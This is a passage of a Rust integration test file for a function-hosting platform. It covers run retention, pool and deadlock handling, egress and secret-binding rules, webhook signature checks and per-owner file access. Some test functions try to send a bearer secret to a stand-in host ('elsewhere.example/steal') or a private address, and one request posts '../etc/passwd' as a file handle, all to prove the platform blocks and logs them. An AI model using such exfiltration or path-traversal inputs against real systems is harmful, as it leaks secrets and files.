    assert_eq!(e.code, ordo_api::ErrorCode::NotFound);
    assert!(
        e.message.contains("ORDO_FN_RUN_RETENTION_DAYS"),
        "{}",
        e.message
    );

    // A tenant's space is answered nothing.
    let e = ops
        .execute(fn_runs::RUNS, "acme", &bound(&[]))
        .await
        .unwrap_err();
    assert_eq!(e.code, ordo_api::ErrorCode::NotFound);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_sweep_deletes_runs_older_than_the_retention_and_keeps_the_rest() {
    let d = door("ordo_fn_runs_sweep", CHATTY, CHATTY_CODE).await;
    for _ in 0..3 {
        let (st, body) = d
            .post(
                "chatty",
                "acme",
                Some("person:ana"),
                None,
                json!({ "n": 0 }),
            )
            .await;
        assert_eq!(st, StatusCode::OK, "{body}");
    }
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();
    const DAY: u64 = 86_400;
    // The first run 15 days old, the second 13, the last today.
    d.pool
        .rows(&format!(
            "UPDATE \"$fnruns\" SET \"started_at\" = CASE \
               WHEN \"seq\" = (SELECT min(\"seq\") FROM \"$fnruns\") THEN {} \
               WHEN \"seq\" = (SELECT max(\"seq\") FROM \"$fnruns\") THEN {now} \
               ELSE {} END",
            now - 15 * DAY,
            now - 13 * DAY
        ))
        .await
        .unwrap();

    let gone = fn_runs::sweep(&d.pool, fn_runs::DEFAULT_RETENTION_DAYS, now)
        .await
        .unwrap();
    assert_eq!(gone, 1, "only the run past 14 days goes");
    assert_eq!(functions::runs(&d.pool, "acme").await.unwrap().len(), 2);
    let left = d
        .pool
        .rows(&format!(
            "SELECT count(*) FROM \"$fnruns\" WHERE \"started_at\" < {}",
            now - 14 * DAY
        ))
        .await
        .unwrap();
    assert_eq!(left[0][0].as_deref(), Some("0"));

    // A second pass finds nothing; a shorter setting takes the next one.
    assert_eq!(fn_runs::sweep(&d.pool, 14, now).await.unwrap(), 0);
    assert_eq!(fn_runs::sweep(&d.pool, 7, now).await.unwrap(), 1);
    assert_eq!(functions::runs(&d.pool, "acme").await.unwrap().len(), 1);
}

/// The run sweep keeps a full pool's class (rule 9): busy by type.
#[tokio::test(flavor = "multi_thread")]
async fn a_full_pool_in_the_run_sweep_is_busy() {
    let db = "ordo_fn_runs_busy";
    ordo_conformance::Fixture::load()
        .expect("fixture")
        .reset(&ordo_conformance::Pg::named(db))
        .expect("seeded");
    let pool = ordo_exec::Pool::connect(ordo_exec::PoolConfig {
        db: db.to_string(),
        size: 1,
        acquire_timeout: std::time::Duration::from_millis(200),
        ..ordo_exec::PoolConfig::from_env()
    })
    .await
    .expect("pool");
    let held = pool.begin().await.expect("the one connection");
    let e = fn_runs::sweep(&pool, 14, 30 * 86_400)
        .await
        .expect_err("no connection to sweep on");
    assert!(e.is_busy(), "{e}");
    drop(held);
}

/// **A full pool under the function table is busy** (AGENTS.md rule 9):
/// `$fncode` read through a pool with no connection free keeps the pool's
/// class, so a deploy's reload and a backfill's table read are asked again
/// rather than serving no functions as if the code were gone.
#[tokio::test(flavor = "multi_thread")]
async fn a_full_pool_under_the_function_table_is_busy() {
    let db = "ordo_fn_table_busy";
    let f = Fixture::from_source(V2, "").expect("the program compiles");
    let admin = Pg {
        db: "postgres".into(),
        ..Pg::default()
    };
    let _ = admin.exec(&format!("DROP DATABASE IF EXISTS {db}"));
    admin.exec(&format!("CREATE DATABASE {db}")).expect("db");
    let pool = ordo_exec::Pool::connect(ordo_exec::PoolConfig {
        db: db.to_string(),
        size: 1,
        acquire_timeout: std::time::Duration::from_millis(200),
        ..ordo_exec::PoolConfig::from_env()
    })
    .await
    .expect("pool");
    let doc = ordo_plan::artifact::program_artifact(&f.schema, &f.registry).unwrap();
    let held = pool.begin().await.expect("the one connection");
    let Err(e) = FnTable::load(&pool, &f.schema, &doc, "v1", &Default::default()).await else {
        panic!("no connection to read `$fncode` on");
    };
    assert!(e.is_busy(), "{e}");
    drop(held);
}

/// A fresh database and `n` pools of 1 connection on it, each standing for
/// one process.
async fn processes(db: &str, n: usize) -> Vec<ordo_exec::Pool> {
    let cfg = ordo_exec::PoolConfig {
        db: db.to_string(),
        size: 1,
        acquire_timeout: std::time::Duration::from_secs(30),
        ..ordo_exec::PoolConfig::from_env()
    };
    ordo_exec::drop_database(&cfg, db).await.expect("drop");
    ordo_exec::create_database(&cfg, db).await.expect("create");
    let mut pools = Vec::new();
    for _ in 0..n {
        let pool = ordo_exec::Pool::connect(cfg.clone()).await.expect("pool");
        pools.push(pool);
    }
    pools
}

/// **Applies running at once all store their code.** Each `ordo apply` of a
/// program with functions stores its code in a process of its own. Storing
/// used to run the function tables' whole DDL as one transaction, on tables
/// already made: `CREATE INDEX IF NOT EXISTS` took SHARE on `$fnruns`, which
/// 2 processes hold together, and `ALTER TABLE` then wanted ACCESS EXCLUSIVE,
/// which each refused the other. Postgres killed one, and its apply was
/// REFUSED with "deadlock detected" (CI run 52108856663, 2026-12-27).
///
/// Every third round starts with no tables, and every third with `$fnruns`
/// as an older version left it, so the DDL is really needed. Hosts boot
/// beside the applies.
#[tokio::test(flavor = "multi_thread", worker_threads = 8)]
async fn applies_storing_code_at_once_never_deadlock() {
    let pools = processes("ordo_fn_store_race", 8).await;
    functions::ensure_tables(&pools[0]).await.expect("made");
    let mut lost = Vec::new();
    for round in 0..60 {
        let before = match round % 3 {
            1 => "DROP TABLE \"$fncode\", \"$fnruns\"",
            2 => "ALTER TABLE \"$fnruns\" DROP COLUMN \"run_key\", DROP COLUMN \"attempt\"",
            _ => "SELECT 1",
        };
        pools[0].rows(before).await.expect("the round's start");
        let start = Arc::new(tokio::sync::Barrier::new(pools.len()));
        let racers: Vec<_> = pools
            .iter()
            .cloned()
            .enumerate()
            .map(|(i, pool)| {
                let start = start.clone();
                tokio::spawn(async move {
                    start.wait().await;
                    if i == 0 {
                        pool.ensure_platform_tables().await.expect("a boot");
                    }
                    let code = format!("export default {{ round: {round}, apply: {i} }}");
                    functions::store_code(&pool, code.as_bytes()).await
                })
            })
            .collect();
        for racer in racers {
            if let Err(e) = racer.await.expect("joined") {
                lost.push(format!("round {round}: {e}"));
            }
        }
    }
    assert!(lost.is_empty(), "{} refused: {lost:#?}", lost.len());
}

/// **Storing code takes no lock on `$fnruns` once the tables are made**, so
/// it waits on nobody who holds one. The other process is stood in for by
/// the lock its `CREATE INDEX IF NOT EXISTS` takes.
#[tokio::test(flavor = "multi_thread")]
async fn storing_code_on_made_tables_waits_on_no_table_lock() {
    let pools = processes("ordo_fn_store_no_lock", 2).await;
    functions::ensure_tables(&pools[0]).await.expect("made");
    let other = pools[0].begin().await.expect("another process");
    other
        .rows("LOCK TABLE \"$fnruns\" IN SHARE MODE")
        .await
        .expect("its lock");
    let stored = tokio::time::timeout(
        std::time::Duration::from_secs(10),
        functions::store_code(&pools[1], b"export default {}"),
    )
    .await;
    other.rollback().await.ok();
    stored
        .expect("storing code waited on a lock on `$fnruns`")
        .expect("stored");
}

#[tokio::test(flavor = "multi_thread")]
async fn the_real_kernel_refuses_a_host_the_secret_is_not_bound_to() {
    let (addr, _seen) = far_end("{}".into()).await;
    // Two hosts allowed; the secret is bound to only one of them. The
    // function sends it to the other.
    let program = "\
secret probeKey for egress.test.invalid\n\
function stray in notes {\n  call() -> json\n  code \"fn/stray.js\"\n  \
egress egress.test.invalid, other.test.invalid\n  secrets probeKey\n}\n";
    let code: &[(&str, &str)] = &[(
        "fn/stray.js",
        r#"export default { async call(i, ctx) {
            await fetch("https://other.test.invalid/", { headers: { authorization: ctx.secret("probeKey").bearer() } });
            return 1;
        } }"#,
    )];
    let d = door_with("ordo_fn_stray", program, code, Kernel::probe(addr)).await;
    let (st, body) = d
        .post("stray", "acme", Some("person:ana"), None, json!({}))
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{body}");
    assert_eq!(body["error"]["code"], "egress_refused");
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs[0].outcome, "secret_host_mismatch");
}

// ── wildcard hosts and blocked calls (owner, 2026-12-24) ─────────────────

/// A secret bound to every name under `test.invalid`; one function that may
/// call any name under it, one that may call any host at all.
const WILD: &str = "\
secret probeKey for *.test.invalid\n\
function sub in notes {\n  call($cases: text(2000)) -> json\n  code \"fn/wild.js\"\n  \
egress *.test.invalid\n  secrets probeKey\n}\n\
function wide in notes {\n  call($cases: text(2000)) -> json\n  code \"fn/wild.js\"\n  \
egress *\n  secrets probeKey\n}\n";

/// Fetches each `[url, withSecret]` case, catching every refusal, and
/// answers what each did.
const WILD_CODE: &[(&str, &str)] = &[(
    "fn/wild.js",
    r#"export default { async call(input, ctx) {
        const out = [];
        for (const [url, secret] of JSON.parse(input.cases)) {
            const headers = secret ? { authorization: ctx.secret("probeKey").bearer() } : {};
            try { const r = await fetch(url, { headers }); out.push("ok " + r.status); }
            catch (e) { out.push(e.code); }
        }
        return out;
    } }"#,
)];

/// `inside.test.invalid` answers a private address, as a name pointed into
/// the deployment's network would.
fn wild_kernel(addr: std::net::SocketAddr, log_blocked: bool) -> Option<Kernel> {
    Some(Kernel {
        far_end: Some(addr),
        secrets: &[("probeKey", VALUE)],
        also: &[("inside.test.invalid", "10.0.0.1:443")],
        log_blocked,
    })
}

fn cases(list: &[(&str, bool)]) -> Value {
    json!({ "cases": serde_json::to_string(&list).unwrap() })
}

/// Every `egress-blocked` entry the security log holds, as
/// `function host reason xcount`.
fn blocked_entries(d: &Door) -> Vec<String> {
    let mut out: Vec<String> = d
        .stream
        .drain_all(ordo_commandlog::Timestamp(u64::MAX / 2))
        .into_iter()
        .filter_map(|e| match &e.kind {
            ordo_secevent::EventKind::EgressBlocked { host, reason } => {
                assert_eq!(e.about, Some(ordo_commandlog::SpaceId("acme".into())));
                assert!(e.first_at <= e.last_at);
                Some(format!("{} {host} {reason} x{}", e.op, e.count))
            }
            _ => None,
        })
        .collect();
    out.sort();
    out
}

#[tokio::test(flavor = "multi_thread")]
async fn wildcards_reach_names_under_them_never_a_private_address_and_blocks_are_logged() {
    let (addr, mut seen) = far_end("{}".into()).await;
    let d = door_with("ordo_fn_wild", WILD, WILD_CODE, wild_kernel(addr, true)).await;
    let far = format!("https://egress.test.invalid:{}/v1/x?key=abc", addr.port());

    // `*.test.invalid`: a name under it is reached, with the secret; the
    // bare domain is not on the list; a private address stays refused.
    let sub = cases(&[
        (&far, true),
        ("https://test.invalid/", false),
        ("https://inside.test.invalid/path?token=sk", false),
    ]);
    for _ in 0..2 {
        let (st, body) = d
            .post("sub", "acme", Some("person:ana"), None, sub.clone())
            .await;
        assert_eq!(st, StatusCode::OK, "{body}");
        assert_eq!(
            body["result"],
            json!(["ok 200", "host_not_allowed", "host_denied"])
        );
    }
    let req = seen.recv().await.expect("the far end was reached");
    assert!(
        req.contains(VALUE),
        "the secret went where both lists match"
    );

    // `*`: any host passes the function's list. The secret still goes only
    // where its own hosts match, and the deny list still holds.
    let (st, body) = d
        .post(
            "wide",
            "acme",
            Some("person:ana"),
            None,
            cases(&[
                (&far, true),
                ("https://elsewhere.example/steal", true),
                ("https://inside.test.invalid/", false),
            ]),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(
        body["result"],
        json!(["ok 200", "secret_host_mismatch", "host_denied"])
    );

    // The run's record keeps each caught block: host, reason, count.
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.len(), 3);
    let first: Value = serde_json::from_str(&runs[0].blocked).unwrap();
    assert_eq!(first[0]["host"], "test.invalid");
    assert_eq!(first[0]["reason"], "host_not_allowed");
    assert_eq!(first[1]["host"], "inside.test.invalid");
    assert_eq!(first[1]["reason"], "host_denied");
    assert_eq!(first[1]["count"], 1);
    for r in &runs {
        assert!(
            !r.blocked.contains("path") && !r.blocked.contains("token"),
            "{}",
            r.blocked
        );
        assert!(!r.blocked.contains("steal") && !r.blocked.contains(VALUE));
    }
    let ops = run_ops(&d);
    let newest = ops
        .execute(fn_runs::RUNS, HOME, &bound(&[]))
        .await
        .unwrap()
        .rows[0]["seq"]
        .as_u64()
        .unwrap();
    let one = ops
        .execute(fn_runs::RUN, HOME, &bound(&[("seq", json!(newest))]))
        .await
        .unwrap();
    assert_eq!(one.rows[0]["blocked"][0]["host"], "elsewhere.example");
    assert_eq!(one.rows[0]["blocked"][0]["reason"], "secret_host_mismatch");
    assert_eq!(one.rows[0]["blockedMore"], 0);

    // The security log: one entry per function, host and reason. The two
    // runs of `sub` collapsed into one entry each.
    assert_eq!(
        blocked_entries(&d),
        [
            "sub inside.test.invalid host_denied x2",
            "sub test.invalid host_not_allowed x2",
            "wide elsewhere.example secret_host_mismatch x1",
            "wide inside.test.invalid host_denied x1",
        ]
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn with_the_log_off_a_block_is_on_the_run_and_not_in_the_security_log() {
    let (addr, _seen) = far_end("{}".into()).await;
    let d = door_with(
        "ordo_fn_wild_off",
        WILD,
        WILD_CODE,
        wild_kernel(addr, false),
    )
    .await;
    let (st, body) = d
        .post(
            "sub",
            "acme",
            Some("person:ana"),
            None,
            cases(&[("https://test.invalid/", false)]),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{body}");
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert!(
        runs[0].blocked.contains("test.invalid"),
        "{}",
        runs[0].blocked
    );
    assert!(blocked_entries(&d).is_empty());
}

// ── a function its trigger wakes (increment 5) ───────────────────────────

const NIGHTLY: &str = "\
function nightly in notes {\n  trigger every day 07:00Z\n  code \"fn/nightly.js\"\n}\n";

const NIGHTLY_CODE: &[(&str, &str)] = &[(
    "fn/nightly.js",
    r#"export default { async call(input, ctx) {
        try { await fetch("https://test.invalid/digest?token=sk"); }
        catch (e) { console.log(e.code); }
        return { at: input.at };
    } }"#,
)];

/// A run the trigger engine hands over runs as `function:<name>@<version>`,
/// and an outbound call it may not make lands on its `$fnruns` row and in
/// the security log, by the path a page call's takes. The page cannot
/// call it.
#[tokio::test(flavor = "multi_thread")]
async fn a_triggered_functions_blocked_call_lands_on_its_run_and_in_the_security_log() {
    use ordo_host::routines::{trigger_key, FunctionSlot, RoutineRunner};
    let (addr, _seen) = far_end("{}".into()).await;
    let d = door_with(
        "ordo_fn_triggered_blocked",
        NIGHTLY,
        NIGHTLY_CODE,
        wild_kernel(addr, true),
    )
    .await;
    let slot = FunctionSlot::default();
    assert!(slot.set(d.runner.clone()).is_ok());
    let runner = RoutineRunner {
        spaces: d.spaces.clone(),
        each_max: 500,
        mail: false,
        functions: slot,
    };
    let schema = d.spaces.deployment().current().fixture.schema.clone();
    let decl = schema
        .functions
        .iter()
        .find(|f| f.name.name == "nightly")
        .expect("declared");
    let (trigger, _) = decl.trigger.as_ref().expect("a trigger");
    let run = ordo_exec::triggers::Run {
        space: ordo_commandlog::SpaceId("acme".into()),
        run_key: "run-1".into(),
        listener: trigger_key("nightly", trigger, "notes", "any"),
        attempts: 1,
        batch: String::new(),
        ids: Vec::new(),
        events: Vec::new(),
    };
    runner
        .run(&run, &d.pool, "fn-test", &|| 1_000, None)
        .await
        .expect("the run finishes");
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.len(), 1);
    assert_eq!(runs[0].function, "nightly");
    assert!(
        runs[0].principal.starts_with("function:nightly@") && !runs[0].principal.contains("behalf"),
        "{}",
        runs[0].principal
    );
    assert_eq!(runs[0].outcome, "ok");
    assert!(
        runs[0].logs.contains("host_not_allowed"),
        "{}",
        runs[0].logs
    );
    let blocked: Value = serde_json::from_str(&runs[0].blocked).unwrap();
    assert_eq!(blocked[0]["host"], "test.invalid");
    assert!(!runs[0].blocked.contains("token"), "{}", runs[0].blocked);
    assert_eq!(
        blocked_entries(&d),
        ["nightly test.invalid host_not_allowed x1"]
    );
    // No door: the page is answered as for a function the program lacks.
    let (st, _) = d
        .post("nightly", "acme", Some("person:ana"), None, json!({}))
        .await;
    assert_ne!(st, StatusCode::OK);
    assert_eq!(functions::runs(&d.pool, "acme").await.unwrap().len(), 1);
}

// ── a webhook signature, checked with a secret the host holds ───────────

/// GitHub's documented example: this secret, this payload, this header.
const GITHUB_SECRET: &str = "It's a Secret to Everybody";
const GITHUB_PAYLOAD: &str = "Hello, World!";
const GITHUB_HEADER: &str =
    "sha256=757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17";

const GITHUB: &str = "\
secret githubHookKey\n\
secret unsetHookKey\n\
function checkGithubHook in notes {\n  call($key: text(40), $body: text(20000), $signature: text(200)) -> json\n  \
code \"fn/github-hook.js\"\n  secrets githubHookKey, unsetHookKey\n}\n";

/// The example in `docs/howto-functions.md`, with the key's name as input.
const GITHUB_CODE: &[(&str, &str)] = &[(
    "fn/github-hook.js",
    r#"
const unhex = (s) => new Uint8Array((s.match(/../g) || []).map((h) => parseInt(h, 16)));
export default {
  async call(input) {
    const key = await crypto.subtle.importKey(
      "secret", input.key, { name: "HMAC", hash: "SHA-256" }, false, ["verify"]);
    const [scheme, hex] = input.signature.split("=");
    if (scheme !== "sha256" || !hex) return { valid: false };
    const valid = await crypto.subtle.verify(
      "HMAC", key, unhex(hex), new TextEncoder().encode(input.body));
    return { valid };
  },
};
"#,
)];

#[tokio::test(flavor = "multi_thread")]
async fn a_function_checks_a_github_signature_with_a_secret_it_never_holds() {
    let kernel = Kernel {
        far_end: None,
        secrets: &[("githubHookKey", GITHUB_SECRET)],
        also: &[],
        log_blocked: true,
    };
    let d = door_with("ordo_fn_github", GITHUB, GITHUB_CODE, Some(kernel)).await;
    let call = |body: &str, signature: &str, key: &str| json!({ "key": key, "body": body, "signature": signature });
    let (st, out) = d
        .post(
            "checkGithubHook",
            "acme",
            Some("person:ana"),
            None,
            call(GITHUB_PAYLOAD, GITHUB_HEADER, "githubHookKey"),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{out}");
    assert_eq!(out["result"]["valid"], true, "{out}");

    // A changed body, or a signature made with another key, is refused.
    let (_, out) = d
        .post(
            "checkGithubHook",
            "acme",
            Some("person:ana"),
            None,
            call("Hello, World?", GITHUB_HEADER, "githubHookKey"),
        )
        .await;
    assert_eq!(out["result"]["valid"], false, "{out}");

    // A declared secret with no value refuses the call and names the command.
    let (st, out) = d
        .post(
            "checkGithubHook",
            "acme",
            Some("person:ana"),
            None,
            call(GITHUB_PAYLOAD, GITHUB_HEADER, "unsetHookKey"),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{out}");
    assert_eq!(out["error"]["code"], "egress_refused");
    assert!(
        out.to_string().contains("ordo secret set unsetHookKey"),
        "{out}"
    );

    // A secret the function does not list is refused, though it is set.
    let (st, out) = d
        .post(
            "checkGithubHook",
            "acme",
            Some("person:ana"),
            None,
            call(GITHUB_PAYLOAD, GITHUB_HEADER, "llmKey"),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{out}");

    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    let mut outcomes: Vec<&str> = runs.iter().map(|r| r.outcome.as_str()).collect();
    outcomes.sort();
    assert_eq!(
        outcomes,
        ["ok", "ok", "secret_not_listed", "secret_not_set"]
    );
    let raw = d
        .pool
        .rows("SELECT \"message\", \"logs\" FROM \"$fnruns\"")
        .await
        .unwrap();
    assert!(!format!("{raw:?}").contains(GITHUB_SECRET));
}

// ── files in (increment 2) ───────────────────────────────────────────────

const ANA_FILE: &str = "a0a0a0a0a0a0a0a0a0a0a0a0a0a0a0a0";
const BEA_FILE: &str = "b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0b0";

/// The blob door's port, as the platform's: each file has one owner and
/// the "row guard" shows it to them alone. Keeps every request it was
/// asked, so a test can see who each read ran as.
struct Shelf {
    asked: Mutex<Vec<ordo_api::blob::BlobRequest>>,
}

impl Shelf {
    fn new() -> Arc<Shelf> {
        Arc::new(Shelf {
            asked: Mutex::new(Vec::new()),
        })
    }

    fn find(&self, req: &ordo_api::blob::BlobRequest) -> Result<(&'static str, Vec<u8>), ApiError> {
        self.asked.lock().unwrap().push(req.clone());
        let files: [(&str, &str, &str, &[u8]); 2] = [
            (
                ANA_FILE,
                "ana",
                "application/pdf",
                b"%PDF-1.7 ana's invoice",
            ),
            (
                BEA_FILE,
                "bea",
                "application/pdf",
                b"%PDF-1.7 bea's payslip",
            ),
        ];
        files
            .iter()
            .find(|(h, owner, _, _)| {
                Some(*h) == req.handle_hex.as_deref() && *owner == req.principal
            })
            .map(|(_, _, mime, bytes)| (*mime, bytes.to_vec()))
            .ok_or_else(|| ApiError::new(ordo_api::ErrorCode::NotFound, "no such blob"))
    }
}

#[async_trait::async_trait]
impl ordo_api::blob::BlobPort for Shelf {
    async fn write(
        &self,
        _req: &ordo_api::blob::BlobRequest,
        _declared_len: u64,
        _mime: &str,
        _body: ordo_api::blob::BlobBody,
    ) -> Result<(), ApiError> {
        panic!("a function never writes a file")
    }

    async fn meta(
        &self,
        req: &ordo_api::blob::BlobRequest,
    ) -> Result<ordo_api::blob::BlobMeta, ApiError> {
        let (mime, bytes) = self.find(req)?;
        Ok(ordo_api::blob::BlobMeta {
            mime: mime.into(),
            size: bytes.len() as u64,
        })
    }

    async fn read(
        &self,
        req: &ordo_api::blob::BlobRequest,
        from: u64,
        len: Option<u64>,
    ) -> Result<ordo_api::blob::BlobRead, ApiError> {
        assert_eq!((from, len), (0, None), "a function reads the whole file");
        let (mime, bytes) = self.find(req)?;
        Ok(ordo_api::blob::BlobRead {
            mime: mime.into(),
            plain_len: bytes.len() as u64,
            bytes,
            from: 0,
            partial: false,
        })
    }
}

const EXTRACT: &str = "\
secret mistralKey for api.mistral.ai

function extractDocument in notes {
  call($file: blob) -> json by member
  code \"fn/extract-document.js\"
  egress api.mistral.ai
  secrets mistralKey
}
";

/// The shape of ellanor's `api/extract-document` (plan §11.2): the file
/// in, out to the OCR service as base64, JSON back.
const EXTRACT_CODE: &[(&str, &str)] = &[(
    "fn/extract-document.js",
    r#"
export default {
  async call(input, ctx) {
    const file = await ctx.blob(input.file);
    const b64 = (await file.bytes()).toBase64();
    const r = await fetch("https://api.mistral.ai/v1/ocr", {
      method: "POST",
      headers: { authorization: ctx.secret("mistralKey").bearer(), "content-type": "application/json" },
      body: JSON.stringify({
        model: "mistral-ocr-latest",
        document: { type: "document_url", document_url: "data:" + file.type + ";base64," + b64 },
      }),
    });
    const j = await r.json();
    return { type: file.type, size: file.size, text: j.content[0].text };
  },
};
"#,
)];

fn files(
    shelf: &Arc<Shelf>,
    settings: functions::FnSettings,
) -> Option<(Arc<dyn ordo_api::blob::BlobPort>, functions::FnSettings)> {
    Some((shelf.clone() as Arc<dyn ordo_api::blob::BlobPort>, settings))
}

#[tokio::test(flavor = "multi_thread")]
async fn extract_document_reads_the_callers_file_and_answers_json() {
    let shelf = Shelf::new();
    let d = door_files(
        "ordo_fn_extract",
        EXTRACT,
        EXTRACT_CODE,
        None,
        files(&shelf, Default::default()),
    )
    .await;
    let (st, body) = d
        .post(
            "extractDocument",
            "acme",
            Some("person:ana"),
            None,
            json!({ "file": ANA_FILE }),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(
        body["result"],
        json!({ "type": "application/pdf", "size": 22, "text": "Groceries for the week" })
    );

    // The read ran as ana, in her tenant, and was attributed to the function.
    {
        let asked = shelf.asked.lock().unwrap();
        assert!(!asked.is_empty());
        for r in asked.iter() {
            assert_eq!(r.principal, "ana");
            assert_eq!(r.space, "acme");
            assert_eq!(r.verb, ordo_api::blob::BlobVerb::Read);
            assert_eq!(
                r.correlation,
                format!("fn.extractDocument.blob:ana:{ANA_FILE}")
            );
        }
    }
    // The file went out as its exact bytes, base64, to the declared host.
    {
        let seen = d.model.seen.lock().unwrap();
        let sent: Value = serde_json::from_slice(&seen[0].body).unwrap();
        let url = sent["document"]["document_url"].as_str().unwrap();
        let b64 = url.strip_prefix("data:application/pdf;base64,").unwrap();
        assert_eq!(b64, "JVBERi0xLjcgYW5hJ3MgaW52b2ljZQ==");
        assert_eq!(seen[0].url, "https://api.mistral.ai/v1/ocr");
    }
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "ok");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_file_the_caller_may_not_read_is_refused_as_not_found() {
    let shelf = Shelf::new();
    let d = door_files(
        "ordo_fn_blob_guard",
        EXTRACT,
        EXTRACT_CODE,
        None,
        files(&shelf, Default::default()),
    )
    .await;
    // Ana names Bea's file. The function reads as Ana, the guard hides
    // Bea's row from her, and she gets the blob door's own answer.
    let (st, body) = d
        .post(
            "extractDocument",
            "acme",
            Some("person:ana"),
            None,
            json!({ "file": BEA_FILE }),
        )
        .await;
    assert_eq!(st, StatusCode::NOT_FOUND, "{body}");
    assert_eq!(body["error"]["code"], "not_found");
    assert!(!body.to_string().contains("payslip"), "{body}");
    assert!(d.model.seen.lock().unwrap().is_empty(), "nothing went out");
    assert!(shelf
        .asked
        .lock()
        .unwrap()
        .iter()
        .all(|r| r.principal == "ana"));
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "blob_not_found");

    // Eve may call functions and may not read files at all: refused at the
    // door, before the code runs or the port is asked.
    let asked_before = shelf.asked.lock().unwrap().len();
    let (st, body) = d
        .post(
            "extractDocument",
            "acme",
            Some("person:eve"),
            None,
            json!({ "file": ANA_FILE }),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{body}");
    assert_eq!(body["error"]["code"], "access_denied");
    assert_eq!(shelf.asked.lock().unwrap().len(), asked_before);
    assert_eq!(functions::runs(&d.pool, "acme").await.unwrap().len(), 1);

    // A value that is not a handle is refused as input.
    let (st, body) = d
        .post(
            "extractDocument",
            "acme",
            Some("person:ana"),
            None,
            json!({ "file": "../etc/passwd" }),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{body}");
    assert_eq!(body["error"]["code"], "invalid_param");
}

#[tokio::test(flavor = "multi_thread")]
async fn the_body_and_file_caps_refuse_and_name_their_settings() {
    let shelf = Shelf::new();
    let d = door_files(
        "ordo_fn_caps",
        EXTRACT,
        EXTRACT_CODE,
        None,
        files(
            &shelf,
            functions::FnSettings {
                body_bytes: 2048,
                blob_bytes: 10,
                ..Default::default()
            },
        ),
    )
    .await;

    // A body over ORDO_FN_BODY_BYTES, refused before the code runs.
    let (st, body) = d
        .post(
            "suggestTitle",
            "acme",
            Some("person:ana"),
            None,
            json!({ "text": "x".repeat(4096) }),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{body}");
    assert_eq!(body["error"]["code"], "bound_violation");
    assert!(body.to_string().contains("ORDO_FN_BODY_BYTES"), "{body}");
    assert!(d.model.seen.lock().unwrap().is_empty());

    // A file over ORDO_FN_BLOB_BYTES, refused on its size alone: the port
    // was asked for the size and never for the bytes.
    let (st, body) = d
        .post(
            "extractDocument",
            "acme",
            Some("person:ana"),
            None,
            json!({ "file": ANA_FILE }),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{body}");
    assert_eq!(body["error"]["code"], "invalid_param");
    assert!(body.to_string().contains("ORDO_FN_BLOB_BYTES"), "{body}");
    assert_eq!(shelf.asked.lock().unwrap().len(), 1, "meta only");
    let runs = functions::runs(&d.pool, "acme").await.unwrap();
    assert_eq!(runs.last().unwrap().outcome, "blob_too_large");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_body_with_a_declared_length_over_the_cap_is_refused_unread() {
    let d = door_files(
        "ordo_fn_declared",
        "",
        &[],
        None,
        files(
            &Shelf::new(),
            functions::FnSettings {
                body_bytes: 1024,
                ..Default::default()
            },
        ),
    )
    .await;
    let text = json!({ "text": "y".repeat(3000) }).to_string();
    let req = Request::builder()
        .method("POST")
        .uri("/fn/suggestTitle")
        .header("x-ordo-space", "acme")
        .header("authorization", "Bearer person:ana")
        .header("content-type", "application/json")
        .header("content-length", text.len().to_string())
        .body(Body::from(text))
        .unwrap();
    let app = ordo_api::function_routes(d.state.clone(), d.runner.clone());
    let resp = app.oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::BAD_REQUEST);
    let bytes = axum::body::to_bytes(resp.into_body(), 1 << 20)
        .await
        .unwrap();
    let body: Value = serde_json::from_slice(&bytes).unwrap();
    let msg = body["error"]["message"].as_str().unwrap();
    assert!(
        msg.contains("3011 bytes") && msg.contains("ORDO_FN_BODY_BYTES"),
        "{msg}"
    );
}

// ── increment 4: ops from functions ─────────────────────────────────────

impl Door {
    /// Runs op `name` as `person` in tenant `acme`, the way the page would.
    async fn op_as(&self, person: &str, name: &str, args: Value) -> Vec<Value> {
        let spec = self
            .state
            .registry
            .current()
            .get(name)
            .unwrap_or_else(|| panic!("no op {name}"));
        let mut bound =
            ordo_api::bind::bind_params(&spec, args.as_object().unwrap()).expect("bound");
        bound
            .0
            .insert("$caller".into(), Value::String(person.to_string()));
        match self
            .state
            .executor
            .execute(&spec, "acme", bound, None, None, None)
            .await
            .unwrap_or_else(|e| panic!("{name} as {person}: {e}"))
        {
            ordo_api::ExecOutcome::Ran(r) => r.rows,
            ordo_api::ExecOutcome::AlreadyApplied => Vec::new(),
        }
    }

    /// Ana's note, made through `createNote` as her.
    async fn anas_note(&self, body: &str) -> String {
        let rows = self
            .op_as(
                "ana",
                "createNote",
                json!({ "title": "untitled", "body": body, "tags": [], "created": "2026-11-01T09:00:00Z" }),
            )
            .await;
        let id = self.op_as("ana", "allNotes", json!({})).await[0]["id"]
            .as_str()
            .unwrap_or_else(|| panic!("no note after {rows:?}"))
            .to_string();
        id
    }

    /// The note as ana reads it.
    async fn note(&self, id: &str) -> Value {
